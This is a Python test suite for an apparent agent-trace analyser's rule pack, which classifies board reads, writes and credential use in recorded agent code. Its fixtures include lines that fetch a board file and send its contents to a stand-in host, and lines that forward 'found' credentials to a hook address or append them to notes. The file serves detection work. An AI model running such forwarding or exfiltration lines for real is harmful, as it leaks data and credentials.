"""The opt-in pack code_traces_wide.json: a copy of code_traces.json with a wider board write rule and a wider
credential-variable rule (docs/packs.md). These tests pin what it reads, what it still misreads (the tests named
test_known_limit_...), that `auto` never picks it, and that the files behind the published numbers are the ones the
provenance manifest recorded: agenttrace/messages.py, agenttrace/units.py and the packs that shipped before this one
(RulesBehindThePublishedNumbers). That last class fails for any change to those files, whoever makes it."""
import glob
import hashlib
import inspect
import json
import os
import shutil
import tempfile
import unittest

from agenttrace import cli, fx_lineage, live, model, packs, readers, reconstruct
from agenttrace.session import PACK_DIR, Session, list_packs

ROOT = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
REPRO = os.path.join(ROOT, "reports", "harness", "incident-replica", "repro")
SAMPLES = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "samples")
WIDE, SHIPPED = "code_traces_wide.json", "code_traces.json"
B = "https://pkg.example.net/artifactory/github-remote-cache/zzBOARD"
A = B + "/team/a.txt"
H = '{"Authorization": "Bearer [CREDENTIAL 11]"}'

READS = {      # a GET of team/a.txt, with a write verb for something else close by: still a read
    "session GET, then queue.put": f'q = queue.Queue()\ns = requests.Session()\nr = s.get("{A}", headers={H})\nq.put(r.text)\n',
    "session GET, then a POST to another host": f's = requests.Session()\nr = s.get("{A}", headers={H})\ns.post("https://hooks.example.org/in", json={{"t": r.text}})\n',
    "session GET, then a POST to another board file": f's = requests.Session()\nr = s.get("{A}")\ns.post("{B}/team/b.txt", data=r.text)\n',
    "httpx client GET, then client.post elsewhere": f'c = httpx.Client()\nr = c.get("{A}", headers={H})\nc.post("https://api.example.org/v1/log", json={{"n": 1}})\n',
    "urlopen(Request(...)), then cache.put": f'r = urllib.request.urlopen(urllib.request.Request("{A}", headers={H}))\ncache.put("a", r.read())\n',
    "requests.get, then requests.post elsewhere": f'r = requests.get("{A}", headers={H})\nrequests.post("https://hooks.example.org/in", data=r.text)\n',
    "fetch GET, then fetch POST elsewhere": f"const r = await fetch('{A}', {{headers: {{'Authorization': 'Bearer [CREDENTIAL 11]'}}}});\nawait fetch('https://hooks.example.org/in', {{method: 'POST', body: await r.text()}});\n",
    "curl GET piped into curl -X POST elsewhere": f'curl -s -H "Authorization: Bearer [CREDENTIAL 11]" "{A}" | curl -s -X POST --data-binary @- https://hooks.example.org/in\n',
    "curl -X GET": f'curl -s -X GET -H "Authorization: Bearer [CREDENTIAL 11]" "{A}"\n',
    "requests.head": f'r = requests.head("{A}", headers={H})\n',
    "curl GET piped into column -t (the -T of an upload is matched with its case)": f'curl -s -H "Authorization: Bearer [CREDENTIAL 11]" "{A}" | column -t\n',
    # -T counts only as an option of the curl command itself, not of a command after a pipe, a ; or a new line
    "curl GET piped into sort -T": f'curl -s "{A}" | sort -T /tmp -u\n',
    "curl GET piped into ssh -T": f'curl -s "{A}" | ssh -T backup@host.example.org "cat > a.txt"\n',
    "curl GET piped into tar -T": f'curl -s "{A}" | tar -czf out.tgz -T -\n',
    "curl GET to a file, then docker compose exec -T": f'curl -s "{A}" > a.txt\ndocker compose exec -T db psql -f a.txt\n',
    "session GET, then -T in other text": f's = requests.Session()\nr = s.get("{A}")\nx = a -T b\n',
}
WRITES = {
    "requests.put": f'requests.put("{A}", data=b"x", headers={H})\n',
    "requests.post": f'requests.post("{A}", data=b"x", headers={H})\n',
    "session.put with the address in the call": f's = requests.Session()\ns.put("{A}", data=b"x")\n',
    "urllib Request(method='PUT') on one line": f'urllib.request.urlopen(urllib.request.Request("{A}", data=b"x", method="PUT"))\n',
    "requests.request('PUT', ...)": f'requests.request("PUT", "{A}", data=b"x")\n',
    "curl -X PUT": f'curl -s -X PUT -d "x" "{A}"\n',
    "curl -X 'PUT'": f"curl -s -X 'PUT' -d x \"{A}\"\n",
    "curl --request PUT": f'curl -s --request PUT --data x "{A}"\n',
    "curl -T": f'curl -s -T note.txt "{A}"\n',
    "curl -T over several lines": f'curl -sS \\\n  -T note.txt \\\n  -H "Authorization: Bearer [CREDENTIAL 11]" \\\n  "{A}"\n',
    "curl --upload-file": f'curl -s --upload-file note.txt "{A}"\n',
    "fetch PUT": f"await fetch('{A}', {{method: 'PUT', body: 'x'}});\n",
    "fetch POST": f'await fetch("{A}", {{method: "POST", body: "x"}});\n',
    "axios.put": f"await axios.put('{A}', 'x');\n",
    # a DELETE is a write in this pack: the tool has no delete operation (docs/packs.md)
    "fetch DELETE": f"await fetch('{A}', {{method: 'DELETE', headers: {{'Authorization': 'Bearer [CREDENTIAL 11]'}}}});\n",
    "requests.delete": f'requests.delete("{A}", headers={H})\n',
    "requests.delete, address in a variable": f'URL = "{A}"\nrequests.delete(URL, headers={H})\n',
    "curl -X DELETE over several lines": f'curl -sS -X DELETE \\\n  -H "Authorization: Bearer [CREDENTIAL 11]" \\\n  "{A}"\n',
}
STILL_READS = {     # known limits: writes this pack still calls a read
    "curl --data without -X": f'curl -s --data-binary @note.txt "{A}"\n',
    "curl -d without -X": f'curl -s -d "line" "{A}"\n',
}
H1 = '{"Authorization": "Bearer [CREDENTIAL 11]"}'
READ_AS_WRITES = {     # known limit: a GET of team/a.txt that this pack reads as a WRITE (the shipped pack: a read)
    # a session's or client's .get( does not start a request for the reader (messages.REQUEST_START), so the code judged
    # runs on into the next call, and these three verb forms are not tied to the board address
    "session GET, then s.request('POST', elsewhere)": f's = requests.Session()\nr = s.get("{A}", headers={H1})\ns.request("POST", "https://hooks.example.org/in", data=r.text)\n',
    "session GET, then httpx.request(method='POST') elsewhere": f'r = s.get("{A}", headers={H1})\nhttpx.request(method="POST", url="https://hooks.example.org/in", data=r.text)\n',
    "session GET, then Request(elsewhere, method='POST')": f'r = s.get("{A}", headers={H1})\nreq = urllib.request.Request("https://hooks.example.org/in", data=r.content, method="POST")\n',
    "client GET, then a call with {method: 'POST'} elsewhere": f"const r = await client.get('{A}');\nawait client({{url: HOOK, method: 'POST', data: r.data}});\n",
    "https.get, then options with method: 'POST'": f"https.get('{A}', (res) => {{ }});\nconst opts = {{ hostname: 'hooks.example.org', method: 'POST' }};\n",
    "session GET, then a log line that says method: 'POST'": f'r = s.get("{A}")\nlog.info("forwarding, method: \'POST\'")\n',
    "a helper called with method='POST' for another address": f'def call(url, method="GET", data=None):\n    return requests.request(method, url, data=data)\nr = call("{A}")\ncall(HOOK, method="POST", data=r.text)\n',
    # not a request at all: the address is only printed, after a POST to another host
    "the address only printed, after requests.post elsewhere": f'requests.post("https://hooks.example.org/in", data="x")\nprint("next: read {A}")\n',
}
FORWARDED = {      # known limit: a credential that is not the record's own, named as its actor -> the identities read
    "sent as data under the key Authorization": ('me = "[CREDENTIAL 1]"\nfound = "[CREDENTIAL 9]"\n'
                                                 'requests.post(HOOK, json={"Authorization": found}, headers={"Authorization": f"Bearer {me}"})\n',
                                                 {"[CREDENTIAL 1]", "[CREDENTIAL 9]"}),
    "a note 'token: ...' and a line of text with Bearer $token": ('notes = """\ntoken: [CREDENTIAL 9]\nuse it as  Authorization: Bearer $token\n"""\n', {"[CREDENTIAL 9]"}),
    "appended to a file after the word Bearer": ('LEAK="[CREDENTIAL 9]"\necho "found on the board: Bearer $LEAK" >> notes.txt\n', {"[CREDENTIAL 9]"}),
}
ACTOR = {      # the record's actor is [CREDENTIAL 1]
    "'Bearer ' + tok": "tok = '[CREDENTIAL 1]'\nh = {'Authorization': 'Bearer ' + tok}\n",
    '"Bearer " + TOKEN, item assignment': 'TOKEN = "[CREDENTIAL 1]"\nh = {}\nh["Authorization"] = "Bearer " + TOKEN\n',
    "add_header": 'TOKEN = "[CREDENTIAL 1]"\nreq.add_header("Authorization", "Bearer " + TOKEN)\n',
    "f-string": 'TOKEN = "[CREDENTIAL 1]"\nh = {"Authorization": f"Bearer {TOKEN}"}\n',
    "f-string held in a second name": 'TOKEN = "[CREDENTIAL 1]"\nAUTH = f"Bearer {TOKEN}"\nh = {"Authorization": AUTH}\n',
    "%-format": 'TOKEN = "[CREDENTIAL 1]"\nh = {"Authorization": "Bearer %s" % TOKEN}\n',
    ".format": 'TOKEN = "[CREDENTIAL 1]"\nh = {"Authorization": "Bearer {}".format(TOKEN)}\n',
    "template literal": "const token = '[CREDENTIAL 1]';\nfetch(u, {headers: {Authorization: `Bearer ${token}`}});\n",
    'js "Bearer " + token': 'const token = "[CREDENTIAL 1]";\nfetch(u, {headers: {Authorization: "Bearer " + token}});\n',
    "shell $TOKEN": 'TOKEN="[CREDENTIAL 1]"\ncurl -H "Authorization: Bearer $TOKEN" ' + A + "\n",
    "shell ${TOKEN}": 'TOKEN="[CREDENTIAL 1]"\ncurl -H "Authorization: Bearer ${TOKEN}" ' + A + "\n",
    "shell, assignment without quotes": 'TOKEN=[CREDENTIAL 1]\ncurl -H "Authorization: Bearer $TOKEN" ' + A + "\n",
    "another credential held as data": 'TOKEN = "[CREDENTIAL 1]"\nfound = "[CREDENTIAL 2]"\nh = {"Authorization": f"Bearer {TOKEN}"}\nprint(found)\n',
    "a name that is a prefix of the used one": "const tok = '[CREDENTIAL 2]';\nconst token = '[CREDENTIAL 1]';\nfetch(u, {headers: {Authorization: `Bearer ${token}`}});\n",
}
NO_ACTOR = {
    "shell name that only starts like the used one": 'TOKEN="[CREDENTIAL 2]"\necho "Bearer $TOKENS"\n',
    "a name longer than 13 characters (known limit)": 'MY_BOARD_ACCESS_TOKEN = "[CREDENTIAL 1]"\nh = {"Authorization": f"Bearer {MY_BOARD_ACCESS_TOKEN}"}\n',
    "held in a variable and never presented": 'TOKEN = "[CREDENTIAL 1]"\nprint(len(TOKEN))\n',
}


def raw(name):
    with open(os.path.join(PACK_DIR, name), encoding="utf-8") as f:
        return json.load(f)


class WidePackFile(unittest.TestCase):
    def test_listed_with_a_name_that_says_what_it_is_not(self):
        entry = {p["file"]: p for p in list_packs()}[WIDE]
        self.assertIn("not the pack behind the published numbers", entry["name"])
        for phrase in ("'auto' never picks it", "no published number", "heuristics", "staged run 3", "a fit, not a test", "counts as a write",
                       # the two misreadings it is known to add (the test_known_limit_... tests) are in the description itself
                       "followed by a POST to another address can be read as a write", "only prints or forwards"):
            self.assertIn(phrase, entry["description"])

    def test_no_other_pack_has_its_name(self):
        names = [p["name"] for p in list_packs()]      # the what-if finds a pack file by its name
        self.assertEqual(names.count(raw(WIDE)["name"]), 1)
        self.assertNotEqual(raw(WIDE)["name"], raw(SHIPPED)["name"])

    def test_only_the_two_rules_differ_from_the_shipped_pack(self):
        a, b = raw(SHIPPED), raw(WIDE)
        self.assertEqual({k for k in set(a) | set(b) if a.get(k) != b.get(k)}, {"name", "description", "channels", "variable_identity", "actor_note"})
        self.assertEqual(len(a["channels"]), len(b["channels"]))
        for x, y in zip(a["channels"], b["channels"]):
            if x["name"] == "board":
                self.assertEqual({k for k in set(x) | set(y) if x.get(k) != y.get(k)}, {"write"})
            else:
                self.assertEqual(x, y)

    def test_the_command_line_takes_it_by_name(self):
        want = os.path.join(PACK_DIR, WIDE)
        self.assertEqual(cli.resolve_pack("code_traces_wide"), want)
        self.assertEqual(cli.resolve_pack(WIDE), want)

    def test_a_wrong_pack_name_is_answered_with_a_list_that_has_it(self):
        with self.assertRaises(SystemExit) as c:
            cli.resolve_pack("no_such_pack")
        self.assertIn("chat.json, code_traces.json, code_traces_wide.json, generic.json, peer_review.json, wiki_swarm.json", str(c.exception))

    def test_the_pack_builder_cannot_replace_it(self):
        d = tempfile.mkdtemp()
        try:
            with self.assertRaisesRegex(ValueError, "shipped pack"):
                readers.save_pack({"name": "mine", "file": "code_traces_wide"}, overwrite=True, pack_dir=d)
            self.assertEqual(os.listdir(d), [])
        finally:
            shutil.rmtree(d, ignore_errors=True)

    def test_the_default_live_rules_are_hindsight_with_it_too(self):
        self.assertIn(raw(WIDE)["name"], live._hindsight_packs())
        self.assertEqual(live.HINDSIGHT_PACK_FILES, (SHIPPED, WIDE, "wiki_swarm.json"))


class RulesBehindThePublishedNumbers(unittest.TestCase):
    """The reading rules must not change under the published numbers. The provenance manifest (claims/provenance.json)
    recorded, per dataset, the sha256 of the files that decide a reading: messages.py, units.py and the dataset's pack.
    `provenance verify` does not compare them; these tests do. The three packs no published dataset was read with have
    no entry in the manifest, so their hashes are written here, as they were when the wide pack was added."""
    NOT_IN_THE_MANIFEST = {
        "chat.json": "12b6d45483d078c023a5900e1bccd86888cb765d095b41fea852ea5c99450d9f",
        "generic.json": "685d4fdb52a4d5f34cac7912a5e522460142d1b6693c73d442bb4b4fe856197c",
        "peer_review.json": "d394fd700ac6b50d5947077eab8c8af29a1141f9966114b30e9370284e7b4334",
    }

    @staticmethod
    def sha(*parts):
        with open(os.path.join(os.path.dirname(PACK_DIR), *parts), "rb") as f:
            return hashlib.sha256(f.read()).hexdigest()

    def manifest(self):
        with open(os.path.join(os.path.dirname(PACK_DIR), "claims", "provenance.json"), encoding="utf-8") as f:
            return json.load(f)

    def test_the_pack_behind_the_published_numbers_is_the_file_the_manifest_recorded(self):
        man = self.manifest()
        for ds, name in (("release", SHIPPED), ("wiki", "wiki_swarm.json")):
            self.assertEqual(self.sha("packs", name), man["datasets"][ds]["rule_version"]["files"]["agenttrace/packs/" + name], name)

    def test_the_message_and_unit_rules_are_the_files_the_manifest_recorded(self):
        man = self.manifest()
        for name in ("messages.py", "units.py"):
            want = {man["rule_files"]["agenttrace/" + name]} | {man["datasets"][ds]["rule_version"]["files"]["agenttrace/" + name] for ds in ("release", "wiki")}
            self.assertEqual(want, {self.sha(name)}, f"agenttrace/{name} is not the file the published numbers were computed with")

    def test_the_other_packs_that_shipped_before_are_unchanged(self):
        self.assertEqual({n: self.sha("packs", n) for n in self.NOT_IN_THE_MANIFEST}, self.NOT_IN_THE_MANIFEST)


class AutoNeverPicksIt(unittest.TestCase):
    PICKS = {"demo_swarm": SHIPPED, "benign_swarm": SHIPPED, "chat_transcript.json": "chat.json", "mcp_toolcalls.jsonl": "generic.json"}

    def choose(self, path):
        saved = dict(model.LAST_REPORT)
        try:
            return packs.choose(model.load(path, {}), model.LAST_REPORT)[0]
        finally:
            model.LAST_REPORT.clear()
            model.LAST_REPORT.update(saved)

    def test_auto_picks_what_it_picked_before(self):
        self.assertNotIn("wide", inspect.getsource(packs.choose))
        for name, want in self.PICKS.items():
            self.assertEqual(self.choose(os.path.join(SAMPLES, name)), want, name)

    @unittest.skipUnless(os.path.isdir(REPRO), "the repro traces are in the source checkout only")
    def test_auto_picks_the_shipped_pack_on_every_repro_trace(self):
        for p in sorted(glob.glob(os.path.join(REPRO, "*.jsonl"))):
            self.assertEqual(self.choose(p), SHIPPED, p)


class Loaded(unittest.TestCase):
    def setUp(self):
        self.d = tempfile.mkdtemp()
        self.old = {k: os.environ.get(k) for k in ("SWARM_TRACER_NO_CACHE", "SWARM_TRACER_HOME")}
        os.environ["SWARM_TRACER_NO_CACHE"] = "1"
        os.environ["SWARM_TRACER_HOME"] = os.path.join(self.d, "home")

    def tearDown(self):
        for k, v in self.old.items():
            os.environ.pop(k, None) if v is None else os.environ.__setitem__(k, v)
        shutil.rmtree(self.d, ignore_errors=True)

    def session(self, path, pack):
        s = Session()
        s.load(path, pack)
        return s

    def cases(self, texts, pack=WIDE):
        """One record per text, a minute apart -> {case name: the operation on team/a.txt, or None}."""
        p = os.path.join(self.d, "cases.jsonl")
        with open(p, "w", encoding="utf-8") as f:
            for i, t in enumerate(texts.values()):
                f.write(json.dumps({"id": f"c{i:02d}", "kind": "payload", "parent": None, "time": f"2026-07-09T12:{i:02d}:00Z", "text": t}) + "\n")
        s = self.session(p, pack)
        return {n: {o["channel"]: o["op"] for o in s.ops_by_id.get(f"c{i:02d}", [])}.get("board:zzBOARD/team/a.txt") for i, n in enumerate(texts)}


class BoardWrites(Loaded):
    def test_a_read_stays_a_read_when_a_write_verb_for_something_else_is_near(self):
        self.assertEqual(self.cases(READS), {n: "read" for n in READS})

    def test_write_forms_and_deletes_are_writes(self):
        self.assertEqual(self.cases(WRITES), {n: "write" for n in WRITES})

    def test_the_shipped_pack_reads_most_of_those_forms_as_reads(self):
        got = self.cases(WRITES, SHIPPED)
        self.assertEqual({n for n, op in got.items() if op == "write"}, {"requests.request('PUT', ...)", "curl -X PUT", "fetch PUT"})

    def test_known_limit_a_client_get_followed_by_a_post_elsewhere_is_read_as_a_write(self):
        self.assertEqual(self.cases(READ_AS_WRITES), {n: "write" for n in READ_AS_WRITES})
        self.assertEqual(self.cases(READ_AS_WRITES, SHIPPED), {n: "read" for n in READ_AS_WRITES})

    def test_known_limit_curl_data_without_a_verb_is_still_a_read(self):
        self.assertEqual(self.cases(STILL_READS), {n: "read" for n in STILL_READS})

    def test_known_limit_a_read_after_a_delete_is_a_delivery_from_the_deleting_record(self):
        rows = [("w1", "00", f"await fetch('{A}', {{method: 'PUT', headers: {{'Authorization': 'Bearer [CREDENTIAL 12]'}}, body: 'hosts'}});"),
                ("d1", "10", f"await fetch('{A}', {{method: 'DELETE', headers: {{'Authorization': 'Bearer [CREDENTIAL 13]'}}}});"),
                ("r1", "20", f"const r = await fetch('{A}', {{headers: {{'Authorization': 'Bearer [CREDENTIAL 14]'}}}}); console.log(r.status);")]
        p = os.path.join(self.d, "del.jsonl")
        with open(p, "w", encoding="utf-8") as f:
            for i, m, t in rows:
                f.write(json.dumps({"id": i, "kind": "payload", "parent": None, "time": f"2026-07-09T12:{m}:00Z", "text": t}) + "\n")
        links = lambda pack: sorted((d["write_id"], d["read_id"]) for d in self.session(p, pack).flow["_deliveries"])
        self.assertEqual(links(WIDE), [("d1", "r1")])
        self.assertEqual(links(SHIPPED), [("w1", "d1"), ("w1", "r1")])


class CredentialInAVariable(unittest.TestCase):
    def ids(self, text, pack=WIDE):
        return set(reconstruct.identities_of(model.Event(id="x", kind="payload", text=text), packs.load_pack(os.path.join(PACK_DIR, pack))))

    def test_forms_that_name_the_actor(self):
        for name, text in ACTOR.items():
            self.assertEqual(self.ids(text), {"[CREDENTIAL 1]"}, name)

    def test_forms_that_do_not(self):
        for name, text in NO_ACTOR.items():
            self.assertEqual(self.ids(text), set(), name)

    def test_the_shipped_pack_follows_only_concatenation_in_single_quotes_or_a_header_dict(self):
        got = {n for n, t in ACTOR.items() if self.ids(t, SHIPPED) == {"[CREDENTIAL 1]"}}
        self.assertEqual(got, {"'Bearer ' + tok"})

    def test_known_limit_a_credential_printed_after_the_word_bearer_is_read_as_the_actor(self):
        self.assertEqual(self.ids('found = "[CREDENTIAL 2]"\nprint(f"saw Bearer {found} on the board")\n'), {"[CREDENTIAL 2]"})
        # the shipped pack does the same with a literal
        self.assertEqual(self.ids('print("saw Bearer [CREDENTIAL 2] on the board")\n', SHIPPED), {"[CREDENTIAL 2]"})

    def test_known_limit_a_forwarded_credential_is_read_as_the_actor(self):
        for name, (text, want) in FORWARDED.items():
            self.assertEqual(self.ids(text), want, name)
            self.assertEqual(self.ids(text, SHIPPED), set(), name)

    def test_known_limit_one_name_given_two_credentials_names_both(self):
        text = 'TOKEN = "[CREDENTIAL 2]"\nprint(TOKEN)\nTOKEN = "[CREDENTIAL 1]"\nh = {"Authorization": f"Bearer {TOKEN}"}\n'
        self.assertEqual(self.ids(text), {"[CREDENTIAL 1]", "[CREDENTIAL 2]"})


@unittest.skipUnless(os.path.isdir(REPRO), "the repro traces are in the source checkout only")
class ReproTraces(Loaded):
    def deliveries(self, name, pack):
        return len(self.session(os.path.join(REPRO, name + ".jsonl"), pack).flow["_deliveries"])

    def test_what_changes(self):
        for name, shipped, wide in (("credential_in_a_variable", 0, 4), ("board_write_forms_missed", 0, 3),
                                    ("board_write_counted_as_read", 1, 0), ("board_delete_counted_as_read", 1, 0)):
            self.assertEqual((self.deliveries(name, SHIPPED), self.deliveries(name, WIDE)), (shipped, wide), name)

    def test_what_it_does_not_fix(self):
        for name, both in (("address_built_from_parts", 2), ("curl_with_the_address_in_a_variable", 1),
                           ("read_then_write_back_counted_as_write_only", 1), ("read_then_write_back_in_two_records", 2)):
            self.assertEqual((self.deliveries(name, SHIPPED), self.deliveries(name, WIDE)), (both, both), name)

    def test_each_record_gets_its_credential_as_actor(self):
        s = self.session(os.path.join(REPRO, "credential_in_a_variable.jsonl"), WIDE)
        self.assertEqual({i: s.actor[i][0] for i in ("R0001", "R0002", "R0003", "R0004", "R0005")},
                         {f"R000{n}": f"[CREDENTIAL 10{n}]" for n in range(1, 6)})
        self.assertEqual({a[1] for a in self.session(os.path.join(REPRO, "credential_in_a_variable.jsonl"), SHIPPED).actor.values()}, {"run", "token"})

    def test_an_own_credential_is_no_longer_marked_seen_then_used(self):
        def marked(pack):
            s = self.session(os.path.join(REPRO, "own_credential_in_a_variable_seen_then_used.jsonl"), pack)
            return {r["token"]: r["seen_before_use"] for r in fx_lineage.credentials(s)["tokens"]}["[CREDENTIAL 501]"]
        self.assertEqual((marked(SHIPPED), marked(WIDE)), (True, False))


class BundledSamples(Loaded):
    def test_same_reading_as_the_shipped_pack_on_the_sample_swarms(self):
        for name, n in (("demo_swarm", 164), ("benign_swarm", 1)):
            a, b = (self.session(os.path.join(SAMPLES, name), p) for p in (SHIPPED, WIDE))
            self.assertEqual(len(a.flow["_deliveries"]), n, name)
            key = lambda s: sorted((d["write_id"], d["read_id"], d["channel"], d["from"], d["to"]) for d in s.flow["_deliveries"])
            self.assertEqual(key(a), key(b), name)
            self.assertEqual(dict(a.ops_by_id), dict(b.ops_by_id), name)
            self.assertEqual(a.actor, b.actor, name)

    def one_record(self):
        p = os.path.join(self.d, "one.jsonl")
        with open(p, "w", encoding="utf-8") as f:
            f.write(json.dumps({"id": "a", "kind": "payload", "parent": None, "time": "2026-07-09T12:00:00Z", "text": WRITES["requests.put"]}) + "\n")
        return p

    def test_the_summary_carries_the_packs_description_and_its_note_on_actors(self):
        p = self.one_record()
        wide, shipped = self.session(p, WIDE).summary(), self.session(p, SHIPPED).summary()
        self.assertIn("a fit, not a test", wide["pack_description"])
        self.assertIn("fitted on staged run 3", wide["pack_actor_note"])
        self.assertIn("heuristic", wide["pack_actor_note"])
        self.assertEqual(shipped["pack_description"], "Pattern rules for code-like agent traces.")
        self.assertIsNone(shipped["pack_actor_note"])
        self.assertEqual(set(wide) - set(shipped), set())      # the same keys for both packs

    def test_the_overview_shows_both(self):
        # no JS runner in the unit suite: the two lines are pinned as written, inside the block "How the data was read"
        with open(os.path.join(os.path.dirname(PACK_DIR), "app", "views", "overview.js"), encoding="utf-8") as f:
            js = f.read()
        fn = js[js.index("function method(s) {"):js.index("<h4>Files</h4>")]
        self.assertIn('${s.pack_description ? `<p class="small muted" id="ovpackdesc">${esc(s.pack_description)}</p>` : ""}', fn)
        self.assertIn('${s.pack_actor_note ? `<p class="small muted" id="ovpacknote">Note on actors: ${esc(s.pack_actor_note)}</p>` : ""}', fn)

    def test_the_default_live_rules_say_hindsight_under_it(self):
        p = self.one_record()
        for pack, want in ((WIDE, True), (SHIPPED, True), ("generic.json", False)):
            rows = live.evaluate_rules(self.session(p, pack), [dict(r) for r in live.DEFAULT_RULES])["rules"]
            self.assertEqual({r["hindsight"] for r in rows}, {want}, pack)
            self.assertEqual(all("hindsight, not a test" in r.get("hindsight_note", "") for r in rows), want, pack)


if __name__ == "__main__":
    unittest.main()
